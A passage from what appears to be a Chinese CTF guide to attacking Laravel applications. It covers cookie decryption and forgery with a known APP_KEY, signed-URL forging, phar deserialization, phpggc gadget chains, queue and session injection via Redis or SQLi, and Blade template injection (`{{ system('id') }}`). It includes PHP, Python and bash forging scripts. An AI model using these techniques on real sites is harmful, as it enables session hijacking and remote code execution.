- **变体 3：cookie 序列化开关不同**。`EncryptCookies::$serialize` 为 true 时明文是 `s:...`，重加密必须 serialize；false 时直接加密原始字符串，混用会"解密成功但应用不认"。
- **变体 4：CBC/GCM 切换**。`tag` 非空就是 GCM，此时 `mac` 为空、完整性靠 AEAD；用 CBC 逻辑去算 MAC 永远是错的，反之 GCM 也没有填充预言。
- **变体 5：5.6.6 及更早无 MAC**。可以直接改密文做 CBC 位翻转/填充预言，但更快的路径通常是拿到 key 后整体重加密。
- **变体 6：session 驱动差异**。`file`（写 `storage/framework/sessions/<id>`）、`database`（`sessions.payload` 是 base64 序列化串）、`redis`（`laravel_session:<id>` 键）、`array`（不落盘，会话不跨请求，伪造无意义）——落点完全不同，先确认驱动。
- **变体 7：签名 URL 的编码坑**。同一组参数用 `+` 与 `%20` 编码会得到不同签名；`Arr::query` 用 RFC3986，用 `urlencode()` 生成会失败。
- **变体 8：CSRF 与 `X-XSRF-TOKEN` 混淆**。`XSRF-TOKEN` cookie 是密文，`X-XSRF-TOKEN` 头要求的是**明文** token（中间件解密 cookie 后比对），直接把密文塞进 header 必然 419。
- **变体 9：phar 触发点不止 Ignition**。任何对可控路径的 `file_exists`/`is_file`/`getimagesize`/`filesize` 都会触发 phar 反序列化，CTF 里常藏在头像裁剪、导入导出、模板预览。
- **变体 10：`APP_KEY` 轮换**。11.x 起支持 `APP_PREVIOUS_KEYS`（旧 key 仍可解），轮换后旧 cookie 不立即失效；反之只改 `APP_KEY` 会让所有在线 session 掉线，可作为"是否被运维发现"的侧信道。
- **变体 11：Laravel 11+ 骨架默认 database 驱动**。`SESSION_DRIVER`/`QUEUE_CONNECTION`/`CACHE_STORE` 默认都是 `database`，落点从文件变成 `sessions`/`jobs`/`cache` 表，别再按 `storage/framework/sessions` 找。
- **变体 12：Octane/RoadRunner 常驻内存**。静态变量与 `$_SERVER` 可跨请求污染，`APP_KEY` 与 session 隔离被打破；打点前先确认是不是 Swoole/FrankenPHP 常驻。
- **变体 13：`phpggc` 链失效的兜底**。加 `-f`（fast destruct）、换编号相邻的链、或把 `PendingBroadcast` 的 `events` 换成 `Bus\Dispatcher`；仍不行就自研：从 `__destruct`/`__wakeup` 的可控属性出发找 sink。
- **变体 14：`_method` 伪装与 `Route::any`**。表单里塞 `_method=PUT/DELETE` 能让只校验 GET 的中间件失效；`Route::any` 会把任意方法都路由到同一个处理器，是"删除接口没鉴权"的常见成因。
- **变体 15：Blade 模板注入**。`Blade::render($userInput)` 或 `view()->make($userInput)` 会让 `{{ }}` 被求值，`{{ system('id') }}` 直接 RCE；常见落点是"邮件模板预览""自定义主题""后台可视化编辑"，前置是用户串进了编译器而不是只当数据。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| `phpggc` | 生成 Laravel gadget 链 | `phpggc -l Laravel` 列全部；`Laravel/RCEn -i` 看版本声明；`-b`/`-u`/`-f` 常用 |
| `laravel-exploits`（ambionics） | CVE-2021-3129 参考实现 | Python3，需要 phar 路径与 log 路径参数 |
| `laravel_crypto_killer` | 无 key 时的已知明文/填充预言工具 | 只在无 MAC 段（≤5.6.6）有意义 |
| `php`（CLI） | 本地验签、重加密、跑 payload | 需 `openssl` 扩展 |
| `python3` + `cryptography` | 批量解 cookie、验 MAC | 无该库时退化为纯 stdlib 验 MAC |
| `curl` + `jq` | 手工打点与 JSON 处理 | `jq -e` 判断 `can_execute_commands` |
| `nuclei` | 批量模板 | `-tags laravel,exposure,debug` |
| `sqlmap` | 写 `jobs` 表/`sessions` 表 | `--sql-query` 需堆叠或 `INTO OUTFILE` 权限 |
| `redis-cli` | 投递队列/读 session | `RPUSH queues:default '<json>'` |
| `composer` | 本地起同版本环境复现 | `composer require laravel/framework:<ver>` |
| `phpggc -i` 输出 | 链与版本对照 | 现场核对，不背表 |
| `Burp`/`Caido` | 改 cookie 重放 | 注意 URL 编码与值前缀 |

### 模板 1：只读解析与验签（不联网、不写目标）

```python
#!/usr/bin/env python3
"""laravel_payload_probe.py —— 解析 Laravel Crypt 载荷、验 MAC、尝试解密。

只读：不联网、不写任何文件。用法：
    python laravel_payload_probe.py --key 'base64:xxxx' --payload '<cookie 原始值>'
"""
import argparse, base64, hashlib, hmac, json

def b64d(s: str) -> bytes:
    s = s.strip().replace("-", "+").replace("_", "/")
    return base64.b64decode(s + "=" * (-len(s) % 4))

def load_key(raw: str) -> bytes:
    raw = raw.strip()
    return b64d(raw[7:]) if raw.startswith("base64:") else raw.encode()

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True)
    ap.add_argument("--payload", required=True)
    a = ap.parse_args()
    key = load_key(a.key)
    data = json.loads(b64d(a.payload))
    missing = [f for f in ("iv", "value", "mac", "tag") if f not in data]
    mode = "GCM" if data.get("tag") else "CBC"
    print(f"cipher={mode} key_len={len(key)} missing={missing or 'none'}")
    if mode == "CBC":
        want = hmac.new(key, data["iv"].encode() + data["value"].encode(), hashlib.sha256).hexdigest()
        print(f"mac={'ok' if hmac.compare_digest(want, data['mac']) else 'BAD'}")
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    except ImportError:
        print("未安装 cryptography，跳过解密（MAC 结论仍然有效）")
        return
    iv, ct = b64d(data["iv"]), b64d(data["value"])
    if mode == "GCM":
        pt = AESGCM(key).decrypt(iv, ct + b64d(data["tag"]), None)
    else:
        d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        pt = d.update(ct) + d.finalize()
    print("plain:", pt.decode("utf-8", "replace")[:300])

if __name__ == "__main__":
    main()
```

### 模板 2：本地重加密（改明文后必须重算 MAC 与 IV）

```php
<?php
// reencrypt.php <APP_KEY> <明文> [serialize:0/1] —— 输出可直接当 cookie 值使用
$key = str_starts_with($argv[1], 'base64:') ? base64_decode(substr($argv[1], 7)) : $argv[1];
$pt  = ($argv[3] ?? '1') === '1' ? serialize($argv[2]) : $argv[2];
$iv  = random_bytes(16);
$ct  = openssl_encrypt($pt, 'AES-256-CBC', $key, OPENSSL_RAW_DATA, $iv);
$iv64 = base64_encode($iv); $v64 = base64_encode($ct);
$mac = hash_hmac('sha256', $iv64 . $v64, $key);            // MAC 覆盖两段 base64 字符串
echo base64_encode(json_encode(['iv' => $iv64, 'value' => $v64, 'mac' => $mac, 'tag' => ''])), "\n";
```

### 模板 3：签名 URL 生成（失败时换 key 形态）

```bash
# sign.sh <APP_KEY> <完整URL不含signature> [ttl]
KEY_B64="${1#base64:}"
RAW_HEX=$(printf '%s' "$KEY_B64" | base64 -d | xxd -p -c 256)   # 解码后的 32 字节
URL="$2"; EXP=$(( $(date +%s) + ${3:-86400} ))
FULL="${URL}$( case "$URL" in *\?*) echo '&';; *) echo '?';; esac )expires=${EXP}"
printf '%s\n' "${FULL}&signature=$(printf '%s' "$FULL" | openssl dgst -sha256 -mac HMAC -macopt hexkey:$RAW_HEX | awk '{print $2}')"
```

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 解密一直失败，但 key 看起来对 | 没剥 `base64:`；或 cipher 配错 | 打印 `strlen($key)` 应为 32（或 16），先按 `tag` 判 CBC/GCM |
| `mac=bad` 但 `decrypt` 能出内容 | MAC 覆盖的是两段 base64 字符串，不是原始字节 | 用 `hash_hmac('sha256', $iv64.$v64, $key)` 重算对比 |
| 改完 cookie 应用像没收到 | `CookieValuePrefix` 值前缀被剥掉/没拼回 | 解密后看明文开头是否为 40 位 hex 加一个竖线（`hash_hmac` 的 sha1 值作前缀） |
| 伪造 `XSRF-TOKEN` 后仍 419 | 把密文当明文塞进 `X-XSRF-TOKEN` 头 | 头里应为解密后的明文 token，与页面 `_token` 一致 |
| 改了 `laravel_session` 却没登录 | cookie 只是 session id，改 id 不改内容 | 直接读服务端存储（file/redis/db）确认目标 id 是否存在 |
| session 文件写了但无效 | 缺 `_token` 或 `login_web_<sha1>` 键拼错 | `sha1('Illuminate\\Auth\\SessionGuard')`，guard 名默认 `web` |
| 签名 URL 一直 `Invalid signature` | 参数顺序/编码变了，或 key 形态不对 | 用目标实际 URL 原文减掉 `signature` 再签；两种 key 各试一次 |
| `_ignition` 404 就断定没有 Ignition | 路由可能被 `register_routes=false` 关掉 | 看异常页是否仍是 Ignition 风格；试 `index.php/_ignition/...` |
| `health-check` 200 就开打 | 200 只说明路由在，不代表 < 2.5.2 | 看 `composer.lock` 里 `facade/ignition` 版本；≥2.5.2 一律 500 |
| phar 段 500 报 `unserialize(): Error at offset` | 日志里非 base64 前缀没洗干净 | 读日志尾部，确认 payload 前没有 `[2026-..] local.ERROR:` 之类文本 |
| 队列投递后毫无反应 | worker 没起，或 `QUEUE_CONNECTION=sync` | 查 `jobs` 表 `attempts` 是否增长、`failed_jobs` 是否新增 |
| `.env` 200 但内容是 HTML | SPA/框架对所有路径兜底 200 | 看 `Content-Type`，或 `head -1` 是否为 `KEY=VALUE` |

## 进阶方向

- **自研链**：从 `PendingBroadcast::__destruct` 之外找入口（`__wakeup` 的 `Faker\Generator`、`Monolog` handler 的 `__destruct`），按目标实际安装的包（`composer.lock` 的 require 段）挑 sink，比套现成链成功率高。
- **Ignition 的非 RCE 用法**：`execute-solution` 可当任意文件读（读 `.env`、`/proc/self/environ`、`storage/logs`），在 2.5.2+ 上即便不能写，读侧也常被忽略。
- **签名 URL 与业务越权组合**：`signed` 只证明 URL 未被篡改，不代表有权限；配合 `auth` 缺失的路由（导出、下载、邀请）才是完整链路。
- **Laravel 11+ 的 `database` 默认**：`sessions`/`jobs`/`cache` 三张表都在同一个库里，一次 SQLi 往往能同时完成会话伪造与队列投递。
- **Octane/FrankenPHP 常驻内存**：静态属性污染、`app()` 容器单例跨请求残留，是传统 FPM 靶场里见不到的面。
- **检测与残留**：`storage/logs` 的写入痕迹、`jobs` 表新增行、`sessions` 表异常 `user_id`、`failed_jobs` 的异常栈，都是蓝队可查的证据点，CTF 里也可用来确认自己的 payload 是否被执行。

## 参考来源

1. Laravel Docs: Encryption — https://laravel.com/docs/11.x/encryption（访问于 2026-12-14）
2. Laravel Docs: Signed URLs — https://laravel.com/docs/11.x/urls#signed-urls（访问于 2026-12-14）
3. Laravel Docs: Session — https://laravel.com/docs/11.x/session（访问于 2026-12-14）
4. Laravel Docs: Queues — https://laravel.com/docs/11.x/queues（访问于 2026-12-14）
5. Laravel Docs: Configuration（`.env` 与 `APP_KEY`） — https://laravel.com/docs/11.x/configuration（访问于 2026-12-14）
6. facade/ignition 仓库 — https://github.com/facade/ignition（访问于 2026-12-14）
7. spatie/laravel-ignition 仓库 — https://github.com/spatie/laravel-ignition（访问于 2026-12-14）
8. NVD: CVE-2021-3129（Ignition debug RCE） — https://nvd.nist.gov/vuln/detail/CVE-2021-3129（访问于 2026-12-14）
9. NVD: CVE-2018-15133（Laravel `X-XSRF-TOKEN` 反序列化） — https://nvd.nist.gov/vuln/detail/CVE-2018-15133（访问于 2026-12-14）
10. ambionics/phpggc（PHP 通用 gadget 链） — https://github.com/ambionics/phpggc（访问于 2026-12-14）
11. ambionics/laravel-exploits（CVE-2021-3129 参考利用） — https://github.com/ambionics/laravel-exploits（访问于 2026-12-14）
12. PHP Manual: Phar 与对象反序列化 — https://www.php.net/manual/en/phar.using.object.php（访问于 2026-12-14）
